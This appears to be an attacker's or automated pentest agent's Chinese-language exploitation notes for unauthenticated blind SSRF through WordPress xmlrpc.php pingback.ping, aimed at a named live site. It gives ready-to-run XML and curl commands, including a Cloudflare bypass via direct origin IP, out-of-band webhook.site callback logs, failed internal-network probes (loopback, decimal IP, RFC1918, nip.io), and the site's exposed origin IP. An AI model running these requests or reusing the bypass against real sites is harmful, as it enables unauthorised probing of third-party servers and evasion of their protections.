# WordPress xmlrpc.php pingback.ping 未授权盲 SSRF（POC 打法）

## 原理与适用面
WordPress 默认在 /xmlrpc.php 开放 pingback.ping 方法（未装 Jetpack / Disable XML-RPC 类插件时）。匿名 POST 该方法并指定 sourceURI，源站会用 wp_safe_remote_get 对 sourceURI 发起服务端 HTTP GET —— 构成无需认证的盲 SSRF 原语。

前提（三条都要）：
1. /xmlrpc.php 可达且 pingback 未被禁用（可先 POST system.listMethods 确认返回含 pingback.ping）；
2. 一个**已存在的站内文章/页面 permalink** 作 targetURI（pingback 校验 target 存在性）；
3. 一个可观察回连的带外地址（webhook.site / dnslog / burp collaborator）。

## 步骤 ①：取合法 targetURI（匿名）
```
GET https://<site>/wp-json/wp/v2/posts?per_page=5&_fields=id,link HTTP/1.1
Host: mygiftocash.com
```
→ HTTP/2 200 [{"id":46905,"link":"https://mygiftocash.com/gift-card-balance-solutions-pros-cons-and-recommendations/"},...]

（REST 被关时，从首页 / /blog/ 列表页爬一条真实文章 URL 亦可。）

## 步骤 ②：触发 pingback.ping
pb.xml（sourceURI=带外地址，targetURI=步骤①的真实 permalink）：
```xml
<?xml version="1.0"?><methodCall><methodName>pingback.ping</methodName><params><param><value><string>https://webhook.site/5fa23c1e-5204-4c15-9c8f-5425e60b5a46/pb1</string></value></param><param><value><string>https://mygiftocash.com/gift-card-balance-solutions-pros-cons-and-recommendations/</string></value></param></params></methodCall>
```
```
curl --noproxy '*' --resolve mygiftocash.com:443:203.161.61.2 \
  -X POST --data-binary @pb.xml -H "Content-Type: text/xml" \
  https://mygiftocash.com/xmlrpc.php
```
→ HTTP/2 200
```
<?xml version="1.0"?><methodResponse><fault><value><struct><member><name>faultCode</name><value><int>0</int></value></member><member><name>faultString</name><value><string></string></value></member></struct></value></fault></methodResponse>
```

**大坑：该站点对成功/失败统一返回 faultCode=0 + 空 faultString**，响应内容完全不能作为判据，唯一可靠判据是带外回连。

## 步骤 ③：带外观测（唯一可靠判据）
```
GET https://webhook.site/token/5fa23c1e-5204-4c15-9c8f-5425e60b5a46/requests?sorting=newest
```
→ 命中记录（成立）：
```
2026-11-06 09:03:05 GET https://webhook.site/5fa23c1e-.../pb1 | ip=203.161.61.2 |
user_agent=WordPress/7.1.4; https://mygiftocash.com; verifying pingback from 172.70.49.108
```
命中即判定 SSRF 成立：回连来源 IP = 源站 IP（203.161.61.2），UA 带 WP pingback 特征串。09:04:16 以 pb_ctrl2 二次命中复现。真实外呼耗时 3.33-3.93s。

## 边界：内网不可达（阴性对照，别再走这条路）
WP 的 pingback 走 wp_safe_remote_get，在**发请求之前**就拒绝以下目标，14 发探测全部无 webhook 回连：
- http://127.0.0.1/（含 :10000、:3306 端口）
- http://2130706433/（十进制 IP）
- http://[::1]/
- http://192.168.1.1/（RFC1918）
- http://127.0.0.1.nip.io/（DNS 解析指向回环的域名）

阴性组耗时 2.06-2.68s，与本地错误路径（2.05-2.24s）一致；真实外呼 3.33-3.93s —— 但由于响应恒为 faultCode 0，**时间侧信道也不可用**，判定只能看 OOB。

## 实际影响（低危）
- 对外部任意 URL 的服务端盲探测 / OOB 触发；
- 暴露源站出口 IP（本次回连 ip=203.161.61.2，与 --resolve 直连源站一致，是绕 Cloudflare 定位源站的旁证）;
- 内网不可达（见阴性对照），无内网横移价值。

## 失败时的常见原因
- targetURI 不是站内真实 permalink → target 校验失败（且统一回 faultCode 0，极易误判"成功"）；
- pingback 被禁用（Jetpack / Disable XML-RPC 插件 / system.listMethods 无 pingback.ping）；
- 前置 Cloudflare/WAF 拦 POST /xmlrpc.php → 用 --resolve 直连源站 IP + Host 头绕前置（本次即如此）；
- webhook 无回连但耗时 >3s → 可能是 webhook.site 抖动，换 dnslog/collaborator 复测；
- sourceURI 用内网地址 → 被 wp_safe_remote_get 发前拒绝，属预期行为不是配置问题。

## 证据落盘
data/tasks/39/i9724/{pb.xml,pb3.xml,pb4.xml,pbprobe.sh,post46905_before.html,blog.html}（provenance：2026-11-06 09:03-09:10 +08，curl 直连源站 + webhook.site 带外观测）